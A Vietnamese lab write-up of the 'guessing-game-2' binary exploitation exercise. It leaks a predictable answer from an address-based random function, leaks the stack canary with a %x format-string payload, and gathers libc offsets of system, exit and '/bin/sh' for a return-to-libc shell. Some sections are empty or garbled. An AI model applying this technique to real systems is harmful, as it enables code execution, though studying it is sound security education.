# CHAIN-OF-THOUGHT

## KIỂM TRA FILE

- Trong thực tế ta không được cung cấp Makefile để có thể biết file mã nguồn có các cờ bảo vệ nào. Nhưng nếu có Makefile ta cũng không được tin tuyệt đối vào nó và dễ bị đánh lừa

- Chuẩn nghiệp vụ:

  - Kiểm tra file nhị phân

    1. Xác định kiến trúc & thông tin tổng quan:

       - Lệnh `file guessing-game-2-vuln` : Là công cụ chuẩn Linux để xác định dạng và bản chất thực của một tập tin
       - Kết quả:

       ```bash
       tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ file guessing-game-2-vuln
       guessing-game-2-vuln: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=e6f790c46aab97c346bc8edb1d04a303ba2eeba0, for GNU/Linux 3.2.0, not stripped
       
       ```

       - Giải thích:
         - `ELF 32-bit` **/** `Intel i386`: Chương trình chạy trên Linux 32-bit
         - `LSB`: Lưu dữ liệu kiểu Little-Endian
         - `executable`: Vùng .text trong RAM được cố định
         - `version 1 (SYSV)`: Dùng chuẩn đóng gói ELF mặc định của Unix/Linux.
         - `dynamically linked`: Không nhúng sẵn thư viện C vào trong file, mà khi chạy mới gọi thư viện bên ngoài.
         - `interpreter /lib/ld-linux.so.2`: Chạy file này trước hàm main()
         - `BuildID[sha1]=...`: Finger Print của file.
         - `for GNU/Linux 3.2.0`: Yêu cầu nhân Linux từ bản 3.2.0 trở lên mới chạy được.
         - `not stripped`: Vẫn giữ nguyên tên nguyên bản do Dev đặt trong file nhị phân

    2. Kiểm tra NX + RELRO:

       - Lệnh: `readelf -l guessing-game-2-vuln | grep GNU_STACK` :
         - readelf là công cụ để đọc các thông tin mô tả file dạng ELF () của linux
         - Lệnh này để đọc phần Program Headers - là nơi chỉ dẫn cho OS phải đối xử với các đoạn trong file thực thi như thế nào
         - \-l (`--program-headers`): Hiển thị **Program Headers**
       - Kết quả:

       ```bash
       tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -l guessing-game-2-vuln
       
       Elf file type is EXEC (Executable file)
       Entry point 0x80490d0
       There are 11 program headers, starting at offset 52
       
       Program Headers:
         Type           Offset   VirtAddr   PhysAddr   FileSiz MemSiz  Flg Align
         PHDR           0x000034 0x08048034 0x08048034 0x00160 0x00160 R   0x4
         INTERP         0x000194 0x08048194 0x08048194 0x00013 0x00013 R   0x1
             [Requesting program interpreter: /lib/ld-linux.so.2]
         LOAD           0x000000 0x08048000 0x08048000 0x0048c 0x0048c R   0x1000
         LOAD           0x001000 0x08049000 0x08049000 0x00478 0x00478 R E 0x1000
         LOAD           0x002000 0x0804a000 0x0804a000 0x00290 0x00290 R   0x1000
         LOAD           0x002ebc 0x0804bebc 0x0804bebc 0x0014c 0x00150 RW  0x1000
         DYNAMIC        0x002ec4 0x0804bec4 0x0804bec4 0x000f8 0x000f8 RW  0x4
         NOTE           0x0001a8 0x080481a8 0x080481a8 0x00044 0x00044 R   0x4
         GNU_EH_FRAME   0x0020d4 0x0804a0d4 0x0804a0d4 0x0005c 0x0005c R   0x4
         GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
         GNU_RELRO      0x002ebc 0x0804bebc 0x0804bebc 0x00144 0x00144 R   0x1 
       
       ```

       - Giải thích:

         | Offset | VirtAddr | PhysAddr | FileSiz | MemSiz | Flg | Align |
         | --- | --- | --- | --- | --- | --- | --- |
         | Vị trí bắt đầu trong file (ổ cứng) | Địa chỉ ảo khi nạp vào RAM | Địa chỉ vật lý | Kích thước trên file | Kích thước trên RAM | Quyền trong RAM: | Độ căn lề bộ nhớ |

         - `LOAD`: Các đoạn được OS bê từ file lên RAM (tách riêng đoạn `R E` chứa mã lệnh và đoạn `RW` chứa dữ liệu → không có vùng nào vừa `W` vừa `E`,
         - `INTERP` **+** `DYNAMIC`: `INTERP` chỉ định trình nạp động (`/lib/ld-linux.so.2`), còn `DYNAMIC` chứa danh sách thư viện cần nạp và các cờ liên kết.
         - `GNU_STACK`: Báo cho OS cấp quyền cho vùng **Stack**. Ở đây là `RW` (không có `E`) → **NX đang BẬT** (cấm chạy mã lệnh trên Stack).
         - `GNU_RELRO`: Khoanh vùng các bảng liên kết/con trỏ nhạy cảm (`.init_array`, `.fini_array`, `.dynamic`, `.got`) để khóa thành **Chỉ đọc** sau khi nạp xong thư viện → **RELRO đang BẬT**
         - `GNU_EH_FRAME`: Chứa thông tin phục vụ xử lý ngoại lệ (Exception Handling) và truy vết ngăn xếp.
         - `NOTE`: Lưu thông tin ghi chú như phiên bản Kernel
         - `PHDR`: Là chính nó (Program Header) là cái đang được in ra

    3. Kiểm tra Stack Canary:

       - Lệnh: `readelf -sW guessing-game-2-vuln | grep stack_chk_fail`
         - \-s (—symbols): Xem tất cả tên và địa chỉ của các hàm, biến toàn cục.
         - \-W (—wide): In thêm thông tin để không bị viết tắt
         - Ta chỉ quan tâm tới việc có hàm`__stack_chk_fail` hay không để kết luận có Stack Cannary:
       - Kết quả:

       ```bash
       tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -sW guessing-game-2-vuln | grep stack_chk_fail
            5: 00000000     0 FUNC    GLOBAL DEFAULT  UND __stack_chk_fail@GLIBC_2.4 (4)
           28: 00000000     0 FUNC    GLOBAL DEFAULT  UND __stack_chk_fail@GLIBC_2.4
           48: 08049450    20 FUNC    GLOBAL HIDDEN    13 __stack_chk_fail_local
       
       ```

       - Giải thích:
         - **Dòng 5 và dòng 28 —** `UND __stack_chk_fail@GLIBC_2.4`**:**
           - Trỏ tới hàm xử lý lỗi Stack Canary nằm trong thư viện ngoài `libc.so.6`. Nhãn `UND` cho biết hàm chưa có địa chỉ trong binary và sẽ được trình nạp động điền lúc chạy.
           - Xuất hiện 2 lần vì `readelf -sW` in cả bảng symbol động `.dynsym` ở dòng 5 và bảng symbol đầy đủ `.symtab` ở dòng 28.
         - **Dòng 48 —** `08049450 ... __stack_chk_fail_local`**:**
           - Là hàm bọc nội bộ dài 20 byte nằm tại địa chỉ `0x08049450` trong section `.text`, chỉ dùng nội bộ bên trong binary.
           - Trên kiến trúc 32-bit, các hàm gọi qua hàm bọc này để thiết lập thanh ghi `EBX` trỏ về bảng GOT, sau đó mới chuyển tiếp sang `__stack_chk_fail` của `libc`.

  - Kiểm tra ASLR:

    - Lệnh:
      - `cat /proc/sys/kernel/randomize_va_space` :
      - `readelf -h guessing-game-2-vuln | grep Type` :

  | Cơ chế | Trạng thái | Ý nghĩa chính |
  | --- | --- | --- |
  | Kiến trúc | `ELF 32-bit i386` | Con trỏ 4 byte, truyền tham số qua Stack |
  | PIE / ASLR | `No PIE` + `ASLR = 2` | Binary chính cố định; Stack, Heap, `libc` ngẫu nhiên |
  | NX | Bật (`RW`) | Không thực thi được mã trực tiếp trên Stack |
  | RELRO | Full RELRO | Bảng GOT chỉ đọc, không ghi đè được |
  | Stack Canary | Bật (`__stack_chk_fail`) | Phát hiện tràn bộ đệm tuyến tính trước khi thoát hàm |

# ĐỌC VÀ PHÂN TÍCH MÃ NGUỒN

## ĐỌC VÀ HIỂU FILE

- Đoạn code trung tâm:

```python
#define BUFSIZE 512

int do_stuff() {
	long ans = (get_random() % 4096) + 1;
	int res = 0;
	
	printf("What number would you like to guess?\n");
	char guess[BUFSIZE];
	fgets(guess, BUFSIZE, stdin);
	
	long g = atol(guess);
	if (!g) {
		printf("That's not a valid number!\n");
	} else {
		if (g == ans) {
			printf("Congrats! You win! Your prize is this print statement!\n\n");
			res = 1;
		} else {
			printf("Nope!\n\n");
		}
	}
	return res;
}

void win() {
	char winner[BUFSIZE];
	printf("New winner!\nName? ");
	gets(winner);
	printf("Congrats: ");
	printf(winner);
	printf("\n\n");
}
```

⇒ Ý đồ đoạn code:

1. Sinh ra một số ngẫu nhiên từ 1 - 4096 qua `(get_random() % 4096) + 1`
2. Đọc chuỗi ký tự người dùng nhập qua `fgets()`
3. Chuyển vừa nhập từ ASCII sang kiểu Long (32-bit)
4. So sánh với số ngẫu nhiên → Nếu đúng trả về res = 1

# TÌM LỖ HỖNG LOGIC

## 1. Hàm get_random()

```python
long get_random() 
{
	return rand;
}
```

```python
long ans = (get_random() % 4096) + 1
```

- **Nghi ngờ:** Đáng lẽ lập trình viên phải viết `return rand();` để gọi hàm sinh số ngẫu nhiên, nhưng trong mã nguồn lại thiếu dấu `()` thành `return rand;`. Do đó, hàm không trả về một số ngẫu nhiên mà lại lấy **địa chỉ của hàm** `rand` trong bộ nhớ ép kiểu sang `long` rồi trả về.

- **Suy luận:**

  - Chương trình dùng cơ chế liên kết động (`dynamically linked`), nên trình liên kết tạo ra bảng **GOT (Global Offset Table)** để trình nạp động điền địa chỉ thực tế trong RAM của các hàm thư viện (`libc.so.6`) vào khi chạy.

  - Chương trình bật **No PIE** (`Type: EXEC`) kết hợp **ASLR mức 2**, tức là các phân đoạn của binary chính (`.text`, `.plt`, `.rodata`, vị trí bảng `.got`) đứng yên, còn **Stack, Heap và thư viện** `libc.so.6` **/** `ld-linux.so.2` bị xáo trộn địa chỉ ở mỗi lần chạy.

  - Vì `rand()` nằm trong `libc.so.6`, giá trị nằm bên trong ô GOT của `rand` (và cũng là giá trị `get_random()` đọc ra) **thay đổi sau mỗi lần chạy** do ASLR.

  - **Tuy nhiên**, ASLR không xáo trộn ngẫu nhiên từng byte mà dịch chuyển địa chỉ nền theo **bội số của 1 trang nhớ (memory page)** trên x86 Linux là 212=4096 byte (`0x1000`).

    212=40962^{12} = 4096

  - Ví dụ ở hệ hex: giả sử địa chỉ hàm `rand()` ban đầu là `0x...1234`, khi ASLR đổi địa chỉ nền theo bội của `0x1000` thì các chữ số đầu đổi thành `0x...2234`, `0x...3234`, `0x...4234`..., còn **3 chữ số hex cuối (**`234`**, tức 12 bit thấp) không bao giờ đổi**.

  - Khi `do_stuff()` thực hiện phép toán `(get_random() % 4096) + 1` (chia dư cho `0x1000`), nó vô tình cắt bỏ toàn bộ phần bit đầu bị ASLR xáo trộn và giữ lại đúng phần cuối bất biến đó.

⇒ **Kết luận:** Dù **vị trí ô GOT của** `rand` **cố định (**`No PIE`**)** và **địa chỉ thực bên trong ô GOT đó đổi mỗi lần chạy (**`ASLR`**)**, phép toán `% 4096` đã **triệt tiêu hoàn toàn phần ngẫu nhiên của ASLR**, khiến `ans` trở thành một hằng số cố định (chỉ phụ thuộc vào phiên bản `libc.so.6`) — cho phép đoán trúng `ans` một cách tất định để luôn đi vào được hàm `win()`.

### CHỨNG MINH

1. Hàm get_random() không sinh ra số mà là địa chỉ con trỏ hàm rand()

- Lệnh: `objdump -d -M intel guessing-game-2-vuln | grep -A 7 "<get_random>:"`

```python
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ objdump -d -M intel guessing-game-2-vuln | grep -A 7 "<get_random>:"
080491e6 <get_random>:
 80491e6:       55                      push   ebp
 80491e7:       89 e5                   mov    ebp,esp
 80491e9:       e8 50 02 00 00          call   804943e <__x86.get_pc_thunk.ax>
 80491ee:       05 ce 2d 00 00          add    eax,0x2dce
 80491f3:       8b 80 3c 00 00 00       mov    eax,DWORD PTR [eax+0x3c]
 80491f9:       5d                      pop    ebp
 80491fa:       c3                      ret
```

- Ta thấy được là hàm get_random() này không gọi hàm rand() để sinh ra số mà chỉ lấy địa chỉ con trỏ của rand() thôi

1. Có bảng GOT và ô nhớ trong bảng chứa địa chỉ hàm rand()

- Lệnh: `readelf -SW guessing-game-2-vuln | grep .got`

```python

```

- Lệnh: `readelf -r guessing-game-2-vuln | grep rand`

```python

```

1. **Con số** `ans` **trong** `do_stuff()` **không hề ngẫu nhiên**

- Lệnh: `ldd guessing-game-2-vuln | grep libc`

```python
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7cd3000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d40000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d17000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7c9d000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d22000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7c77000)
```

⇒ Địa chỉ thư viện do ASLR xóa trộn có quy luật là một kích thước trang nhớ

- Lệnh: `readelf -s guessing-game-2-libc.so.6 | grep " rand@@"`

```python
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s guessing-game-2-libc.so.6 | grep " rand@@"
  1728: 000405c0     5 FUNC    GLOBAL DEFAULT   15 rand@@GLIBC_2.0
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s guessing-game-2-libc.so.6 | grep " rand@@"
  1728: 000405c0     5 FUNC    GLOBAL DEFAULT   15 rand@@GLIBC_2.0
```

⇒ `0x000405c0` **không phải địa chỉ trong RAM**, mà là **khoảng cách (offset)** tính từ byte đầu tiên của file `libc.so.6` tới chỗ đặt hàm `rand.` . Khoảng cách này là bất biến và chỉ có địa chỉ đầu của thư viện `libc.so.6`chứa nó là thay đổi

### KẾT LUẬN

1. **Ba chữ số hex cuối của hàm** `rand()` **luôn cố định:**

   - `Base Address` của `libc.so.6` khi ASLR cấp phát luôn tận cùng bằng `000` (chia hết cho `4096 = 0x1000`).
   - `Offset` của hàm `rand` bên trong `guessing-game-2-libc.so.6` luôn cố định là `0x000405c0`.
   - Do đó, địa chỉ thực của `rand()` (`Base Address + Offset`) luôn có dạng `0xf7...5c0` — phần đầu thay đổi theo ASLR, nhưng **3 chữ số hex cuối luôn bất biến là** `0x5c0` **(**`1472`**)**.

2. **Tính giá trị cố định của** `ans` **trong ngôn ngữ C:**

   - Vì địa chỉ `0xf7...5c0` bắt đầu bằng `f` (bit dấu cao nhất bằng `1`), kiểu `long` 32-bit có dấu coi **cả địa chỉ này là một số âm**.

   - Trong C, phép chia lấy dư `% 4096` với số âm sẽ cho phần dư âm tương ứng:

     $$\
     1472 - 4096 = -2624\
     $$

   - Cuối cùng cộng thêm `1` theo biểu thức `(get_random() % 4096) + 1`:

     $$\
     \\texttt{ans} = (-2624) + 1 = \\mathbf{-2623}\
     $$

⇒ **Chốt:** Dù ASLR chạy lại bao nhiêu lần, giá trị `ans` trong `do_stuff()` **luôn cố định bằng** `-2623` trên thư viện chuẩn của bài lab, khiến bước đoán số không còn tính ngẫu nhiên.

## 2. Hàm win()

```python
void win() {
	char winner[BUFSIZE];
	printf("New winner!\nName? ");
	gets(winner);
	printf("Congrats: ");
	printf(winner);
	printf("\n\n");
}
```

- **Nghi ngờ:**

  - Trong hàm này mảng `winner`chỉ được cấp 512 bytes nhưng hàm `gets()` lại không giới hạn độ dài từ `stdin()`
  - Hàm printf() hiện tại truyền thẳng biến winner làm tham số đầu tiên thay vì viết `printf("%s", winner)`

- Suy luận:

  - Ta có thể lợi dụng `gets()` để thực hiện Buffer-Overflow để chạm tới Return Address nhưng ta đã biết kiến trúc của chương trình này có **Stack Canary**, **NX** chặn đứng.
  - Ta cũng có thể lợi dụng `printf()` để thực hiện Format-string Vuln để đọc và làm lỗ đại chỉ nhạy cảm nhưng ASLR luôn thực hiện xáo trộn địa chỉ.
  - Nhưng ta thấy rằng trong hàm `main()` có một vòng lặp vô hạn `while(1)`.

  ```python
  while (1) 
  {
  		res = do_stuff();
  		if (res) 
  		{
  			win();
  		}
  		
  	}
  
  ```

### Kết luận

- Ta có thể kết hợp cả 3 `while(1)` **+** `printf(winner)` **+** `gets(winner)` để có thể bypass được kiến trúc phòng thủ của chương trình.
- Vai trò của cả 3:
  - printf() giúp ta phá vỡ kiến trúc Stack Canary nhờ đọc được Byte Canary khiến cho OS kiểm tra Payload hợp lệ và không gây crash
  - while(1) giúp ta chạy chương trình liên tục để thông tin ta biết được không bị thay đổi nhờ vậy biết được Byte Canary là gì có thể lấy đó để Exploit
  - gets() giúp ta ghi đè lên stack và cả byte cannary để lên tới return address luôn và chiếm quyền Shell

# KỊCH BẢN TẤN CÔNG

- **Giai đoạn 1 (**`get_random()` **+** `% 4096`**) — Mở cửa vào** `win()`**:**
  - Trong `main()`, nếu không vượt qua được phép so sánh `g == ans` ở `do_stuff()` thì hàm `win()` **không bao giờ được gọi**.
  - Vì vậy Giai đoạn 1 là điều kiện cần để chạm tới `win()`.
- **Giai đoạn 2 (**`while(1)` **+** `printf(winner)` **+** `gets(winner)`**) — Vô hiệu hóa các lớp bảo vệ trong** `win()`**:**
  - Chỉ khi đã vào được `win()`, hai lỗi `printf(winner)` và `gets(winner)` mới xuất hiện để tác động lên Stack Frame và các lớp bảo vệ (Canary, ASLR, NX).

# EXPLOIT

## Tìm Stack Canary

- Ta có thể sử dụng trình debugger để đọc mã nhị phân để tìm ra Stack Cannary
- Lệnh: `gdb ./guessing-game-2-vuln` → `disas main`

```python
   0x0804931e <+0>:     push   ebp
   0x0804931f <+1>:     mov    ebp,esp
   0x08049321 <+3>:     push   ebx
   0x08049322 <+4>:     sub    esp,0x214
   0x08049328 <+10>:    call   0x8049120 <__x86.get_pc_thunk.bx>
   0x0804932d <+15>:    add    ebx,0x2c8f
   0x08049333 <+21>:    mov    eax,gs:0x14
   0x08049339 <+27>:    mov    DWORD PTR [ebp-0xc],eax
   ...
   ...
   0x08049399 <+123>:   mov    eax,DWORD PTR [ebp-0xc]
   0x0804939c <+126>:   sub    eax,DWORD PTR gs:0x14
   0x080493a3 <+133>:   je     0x80493aa <win+140>
   0x080493a5 <+135>:   call   0x8049450 <__stack_chk_fail_local>
   0x080493aa <+140>:   mov    ebx,DWORD PTR [ebp-0x4]
   0x080493ad <+143>:   leave
   0x080493ae <+144>:   ret
```

1. **Ở đầu hàm — Đặt "tem niêm phong" lên Stack:**

   ```
   0x08049333<+21>:    moveax,gs:0x14
   0x08049339<+27>:    mov    DWORD PTR[ebp-0xc],eax
   
   ```

   - `gs:0x14` là ngăn nhớ riêng mà hệ điều hành dùng để cất một con số bí mật ngẫu nhiên (gốc).
   - Khi hàm `win()` vừa chạy, nó lấy bản sao của con số bí mật này đặt xuống vị trí `[ebp-0xc]` trên Stack

2. **Ở cuối hàm — Bằng chứng chắc chắn đây là Stack Canary:**

   ```
   0x08049399<+115>:   moveax, DWORD PTR[ebp-0xc]
   0x0804939c<+118>:   subeax, DWORD PTRgs:0x14
   0x080493a3<+125>:   je0x80493aa<win+132>
   0x080493a5<+127>:   call0x8049450<__stack_chk_fail_local>
   
   ```

   - Trước khi hàm `win()` kết thúc, chương trình đọc lại con số ở `[ebp-0xc]` rồi đem trừ đi con số gốc ở `gs:0x14`.
   - Nếu bằng `0` (`je`): tem niêm phong còn nguyên → hàm thoát ra bình thường.
   - Nếu khác `0`: dữ liệu nhập vào đã tràn qua làm hỏng tem → chương trình lập tức gọi `__stack_chk_fail_local` để dừng khẩn cấp.

**⇒ CHẮC CHẮN** `[EBP - 0xC]` **LÀ BYTE CANARY**

## HÌNH DUNG STACK

- Ta chỉ cần hình dung được Stack khi vào hàm win() như nào là đủ.
- Khi đọc mã asm của chương trình ta có thể dự vào dữ kiện sau để hình dung ngay stack như thế nào mà không bị rối

```python
   0x08049353 <+53>:    lea    eax,[ebp-0x20c]
   0x08049359 <+59>:    push   eax
   0x0804935a <+60>:    call   0x8049050 <gets@plt>
```

- Trước khi gọi hàm gets() chương trình phải tìm byte đầu tiên của mảng `char winner[BUFSIZE]` ở đâu để đưa vào thanh ghi eax để làm tham số đầu vào cho hàm gets().

⇒ Từ đây ta biết được vị trí của byte đầu của mảng so với thanh ghi ebp là \[ebp-0x20c\] - Tức là cần chèn đủ tổng cộng (0x20c + 0x4) bytes là lên được tới Saved EBP và thêm 4 bytes nữa để lên được return address

- Nhưng để lên được tới return address mà khiến return address được rút ra và chạy được thành công thì phải biết được giá trí của Byte Canary là gì
- Rất may là ta chương trình được bọc trong vòng lặp vô hạn while(1) → Có nghĩa là ta có thể sử dụng lỗ hổng Format-string từ printf() để nhảy lên tới \[ebp - 0xc\] để đọc giá trị tại đó mà không lo giá trị đó sẽ bị thay đổi

## Tìm giá trị của Stack Canary

- Ta có thể nó bằng cách sử dụng lỗ hổng format-string để đọc giá trị trong vùng Stack
- Khi ta chèn ký tự byte lệnh như ‘%’ thì CPU hiểu là cộng thêm cho ESP 4 bytes để có thể đọc giá trị tại đó.
- Mục tiêu của ta là đọc được ô \[ebp - 0xc\] thế nên ta phải xác định được khoảng cách bytes từ ESP tới byte đầu tiên của mảng char winner là bao nhiêu rồi từ đó mới chèn lên tiếp tới ebp - 0xc.
- Ta có thể xác định từ ESP lên Byte đầu của mảng char winner bằng cách nhập Payload như sau: `AAAA.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x`
- kết quả:

```python
Name? AAAA.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x
Congrats: AAAA.200.f7ebf5c0.804932d.1.fffff5c1.fffff5c1.41414141.2e78252e.252e7825.78252e78.2e78252e.252e7825.78252e78.2e78252e.252e7825.78252e78.2e78252e.252e7825.78252e78.2e78252e.252e7825
```

- Ta có thể thấy cứ một dấu ‘.’ từ ‘*AAAA’* có nghĩa là ESP được thêm 4 bytes để đọc giá trị ô đó dưới dạng hex.

- Ta quan sát và thấy sau dấu ‘.’ thứ 7 là giá trị ‘*41414141’ →* Tức là từ ESP lúc này cần thêm 7 x 4 = 28 Bytes để chạm tới mảng char winner và byte thứ 29 là byte của mảng.

- Ta có thể xác định được tổng khoảng cách là

  - 28: bytes để nhảy lên mảng char winner

  - 524 bytes để đi tới Save EBP.

  - Lùi lại 12 Bytes để đọc được Stack Canary

    ⇒ Tổng cộng là 28 + 524 - 12 = 540 byte

# TÌM CÁCH THỰC HIỆN RET-2-LIBC

## 1. Tìm địa chỉ trong GOT liên quan tới rand()

- Lệnh: `readelf -r guessing-game-2-vuln`

```python
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -r guessing-game-2-vuln | grep "rand"
0804bff8  00000c06 R_386_GLOB_DAT    00000000   rand@GLIBC_2.0
```

- Địa chỉ 0804bff8 chính là địa chỉ trong bảng GOT.
- Địa chỉ 0804bff8 chứa tiếp địa chỉ nơi mà thực thi lệnh rand()

## 2. Tìm base_address của libC

- Ta sử dụng địa chỉ 0804bff8 để bỏ vào mảng char winner để tận dụng lỗ hổng format-string từ printf() để vào Địa chỉ 0804bff8 và đọc giá trị trong đó - là một địa chỉ khác

## 3. Tìm offset của system() + exit() + “\\bin\\sh”

- lệnh

  - `readelf -s libc.so.6 | grep -E " (system|exit)@@"`

  ```python
  tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s libc.so.6 | grep -E " (system|exit)@@"
     579: 0003e5b0    35 FUNC    GLOBAL DEFAULT   15 exit@@GLIBC_2.0
    1147: 0004f8e0    55 FUNC    WEAK   DEFAULT   15 system@@GLIBC_2.0
  
  ```

  ⇒ system(): 0x0004f8e0 | exit(): 0x0003e5b0

  - `strings -a -t x libc.so.6 | grep "/bin/sh"`

  ```python
  tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ strings -a -t x libc.so.6 | grep "/bin/sh"
  1bcde8 /bin/sh
  
  ```

  ⇒ \\bin\\sh: 0x1bcde8